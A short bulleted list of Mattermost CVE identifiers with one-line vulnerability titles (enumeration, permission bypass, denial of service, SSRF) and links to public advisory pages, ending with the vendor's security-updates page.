- CVE-2025-14350, team enumeration via channel mentions — https://www.sentinelone.com/vulnerability-database/cve-2025-14350/
- CVE-2025-41443, guest public-channel discovery — https://advisories.gitlab.com/golang/github.com/mattermost/mattermost/server/v8/CVE-2025-41443/
- CVE-2026-6343, Playbooks public/private permission bypass (GHSA-m79q-8qf5-v622) — https://github.com/advisories/GHSA-m79q-8qf5-v622
- CVE-2026-20719, external-SVG link-embed DoS (GHSA-86vc-mg26-fj6x) — https://github.com/advisories/GHSA-86vc-mg26-fj6x
- CVE-2026-26246, PSD-upload memory-exhaustion DoS — https://app.opencve.io/cve/CVE-2026-26246
- CVE-2026-96259, outgoing-OAuth-endpoint SSRF — https://www.sentinelone.com/vulnerability-database/cve-2026-96259/
- CVE-2026-4339, Agents-plugin MCP attachment-URL SSRF — https://cvefeed.io/vuln/detail/CVE-2026-4339
- Mattermost security updates (authoritative advisory list / MMSA records) — https://mattermost.com/security-updates/
